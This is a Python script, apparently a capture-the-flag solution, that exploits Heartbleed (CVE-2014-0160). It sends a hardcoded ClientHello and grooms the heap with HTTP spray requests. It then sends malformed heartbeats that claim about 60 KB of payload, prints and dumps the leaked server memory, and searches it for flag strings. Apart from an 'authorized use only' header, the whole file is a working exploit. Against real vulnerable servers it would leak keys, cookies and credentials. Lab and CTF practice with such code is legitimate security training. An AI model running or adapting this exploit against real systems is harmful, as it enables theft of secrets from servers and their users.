#!/usr/bin/env python3
# AUTHORIZED USE ONLY — for your lab/CTF target.
import argparse, re, select, socket, struct, sys, time
from typing import Optional, Tuple
import struct

# ------------------------ utils ------------------------
def h2b(s: str) -> bytes:
    return bytes.fromhex("".join(s.split()))

def hex_to_ascii_only(data: bytes) -> str:
    return "".join(chr(b) if 32 <= b <= 126 else "." for b in data)

def recvall(sock: socket.socket, length: int, timeout: float = 5.0) -> Optional[bytes]:
    end = time.time() + timeout
    out = bytearray()
    while len(out) < length:
        rem = end - time.time()
        if rem <= 0:
            return None
        r, _, _ = select.select([sock], [], [], min(5.0, rem))
        if not r:
            continue
        chunk = sock.recv(length - len(out))
        if not chunk:
            return None
        out += chunk
    return bytes(out)

def recv_tls_record(sock: socket.socket, timeout: float = 5.0) -> Tuple[Optional[int], Optional[int], Optional[bytes]]:
    hdr = recvall(sock, 5, timeout)
    if hdr is None:
        return (None, None, None)
    typ = hdr[0]
    ver = int.from_bytes(hdr[1:3], "big")
    ln  = int.from_bytes(hdr[3:5], "big")
    body = recvall(sock, ln, timeout)
    if body is None:
        return (None, None, None)
    return (typ, ver, body)

# -------------------- rolling aggregator --------------------
class LeakAgg:
    def __init__(self, cap: int = 8 << 20):
        self.cap = cap
        self.buf = bytearray()
    def add(self, chunk: bytes):
        self.buf += chunk
        if len(self.buf) > self.cap:
            del self.buf[:len(self.buf) - self.cap]
    def search(self):
        hits=[]
        for pat in (rb'flag\{[^}\r\n]{0,300}\}', rb'ctf\{[^}\r\n]{0,300}\}'):
            for m in re.finditer(pat, self.buf, flags=re.I):
                try: hits.append(m.group(0).decode('latin1','ignore'))
                except: pass
        return hits

# ------------------------ TLS blobs ------------------------
# TLS 1.1 ClientHello with heartbeat extension (classic PoC)
CLIENT_HELLO = h2b("""
  16 03 02 00 dc 01 00 00 d8 03 02 53 43 5b 90 9d 9b 72 0b bc
  0c bc 2b 92 a8 48 97 cf bd 39 04 cc 16 0a 85 03 90 9f 77 04
  33 d4 de 00 00 66 c0 14 c0 0a c0 22 c0 21 00 39 00 38 00 88
  00 87 c0 0f c0 05 00 35 00 84 c0 12 c0 08 c0 1c c0 1b 00 16
  00 13 c0 0d c0 03 00 0a c0 13 c0 09 c0 1f c0 1e 00 33 00 32
  00 9a 00 99 00 45 00 44 c0 0e c0 04 00 2f 00 96 00 41 c0 11
  c0 07 c0 0c c0 02 00 05 00 04 00 15 00 12 00 09 00 14 00 11
  00 08 00 06 00 03 00 ff 01 00 00 49 00 0b 00 04 03 00 01 02
  00 0a 00 34 00 32 00 0e 00 0d 00 19 00 0b 00 0c 00 18 00 09
  00 0a 00 16 00 17 00 08 00 06 00 07 00 14 00 15 00 04 00 05
  00 12 00 13 00 01 00 02 00 03 00 0f 00 10 00 11 00 23 00 00
  00 0f 00 01 01
""")

def build_hb_body(claim_kb: int) -> bytes:
    """
    Heartbeat request:
      type=1, payload_length=<claim>, actual payload=1 byte, padding>=16 bytes.
    """
    claim = max(1, min(claim_kb * 1024, 0xFFFF))  # cap at 65535
    payload = b'Z'
    padding = b'Y' * 32
    return b'\x01' + struct.pack('!H', claim) + payload + padding

def build_hb_record(tls_version: int, claim_kb: int) -> bytes:
    body = build_hb_body(claim_kb)
    return b'\x18' + tls_version.to_bytes(2, 'big') + len(body).to_bytes(2, 'big') + body

# ------------------------ warm (HTTP:80) ------------------------
def warm_http(host: str, port: int = 80, path: str = "/warm", timeout: float = 0.6) -> None:
    """
    Minimal HTTP GET to /warm?.... We only need the handler to run.
    """
    try:
        with socket.create_connection((host, port), timeout=timeout) as ws:
            req = f"GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode()
            ws.sendall(req)
            try:
                ws.recv(256)  # best-effort drain
            except Exception:
                pass
    except Exception:
        pass  # never fail the attack if warm times out

# ------------------------ core flow ------------------------
def send_client_hello(s: socket.socket):
    s.sendall(CLIENT_HELLO)

def wait_for_server_hello_done(s: socket.socket) -> Optional[int]:
    last_ver = None
    while True:
        typ, ver, body = recv_tls_record(s, timeout=10.0)
        if typ is None:
            return None
        last_ver = ver
        if typ == 0x16 and body and body[0] == 0x0E:  # Handshake, ServerHelloDone
            return last_ver

def do_attack(host: str, tls_port: int, warm_port: int, attempts: int, hb_per_conn: int,
              warm_cycles: int, dump_path: Optional[str], verbose: bool) -> int:
    agg = LeakAgg(cap=8 << 20)

    # Predefined mixed-size sprays to hit multiple malloc bins
    spray_sets = [
        "4k,8k,12k,16k,24k",
        "6k,10k,20k",
        "3k,5k,7k,9k,11k,15k",
    ]

    for attempt in range(attempts):
        with socket.create_connection((host, tls_port), timeout=5.0) as s:
            if verbose:
                print(f"[>] TLS connect {attempt+1}/{attempts} to {host}:{tls_port}")
            send_client_hello(s)
            ver = wait_for_server_hello_done(s)
            if ver is None:
                if verbose: print("[!] No ServerHelloDone")
                continue

            # --- Repeated warm cycles: regen + mixed sprays ---
            for c in range(warm_cycles):
                qs = spray_sets[c % len(spray_sets)]
                # First call forces a fresh big allocation AFTER TLS buffers
                warm_http(host, port=warm_port, path=f"/warm?regen=1&spray={qs}&noise=64", timeout=0.5)
                time.sleep(0.02)
                # Follow-up churn only (shape free lists a bit more)
                warm_http(host, port=warm_port, path=f"/warm?spray={qs}&noise=64", timeout=0.5)
                time.sleep(0.02)

            # --- Send several malformed heartbeats on this same TLS conn ---
            hb = build_hb_record(ver, 60)
            for j in range(hb_per_conn):
                s.sendall(hb)
                typ, _, body = recv_tls_record(s, timeout=5.0)
                if typ is None:
                    break
                if typ == 0x18 and body:
                    # 1) Always print ASCII heartbeat payload (your request)
                    ascii_view = hex_to_ascii_only(body)
                    print(ascii_view)
                    # 2) Add to rolling buffer & optionally dump
                    agg.add(body)
                    if dump_path:
                        with open(dump_path, "ab") as f:
                            f.write(body)
                    # 3) Try to spot flags spanning records
                    hits = agg.search()
                    if hits:
                        print("[+] FLAG(s):", *hits, sep="\n    ")
                        return 0
                elif typ == 0x15:
                    if verbose: print("[ ] TLS Alert")
                    break

    print("[-] No flag observed. Increase REPEATS on server and/or attempts/hb_per_conn.")
    return 1

# ------------------------ CLI ------------------------
def main():
    ap = argparse.ArgumentParser(description="Heartbleed (CVE-2014-0160) tester — authorized use only")
    ap.add_argument("host")
    ap.add_argument("-p", "--port", type=int, default=443, help="TLS port (default 443)")
    ap.add_argument("--warm-port", type=int, default=80, help="HTTP port for /warm (default 80)")
    ap.add_argument("--attempts", type=int, default=10, help="TLS connections (default 10)")
    ap.add_argument("--hb-per-conn", type=int, default=8, help="heartbeats per TLS connection (default 8)")
    ap.add_argument("--warm-cycles", type=int, default=3, help="number of warm cycles before HB (default 3)")
    ap.add_argument("--dump", help="append raw heartbeat payloads to file")
    ap.add_argument("-v", "--verbose", action="store_true", help="verbose output")
    args = ap.parse_args()

    rc = do_attack(
        host=args.host,
        tls_port=args.port,
        warm_port=args.warm_port,
        attempts=args.attempts,
        hb_per_conn=args.hb_per_conn,
        warm_cycles=args.warm_cycles,
        dump_path=args.dump,
        verbose=args.verbose,
    )
    sys.exit(rc)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Interrupted")
        sys.exit(130)
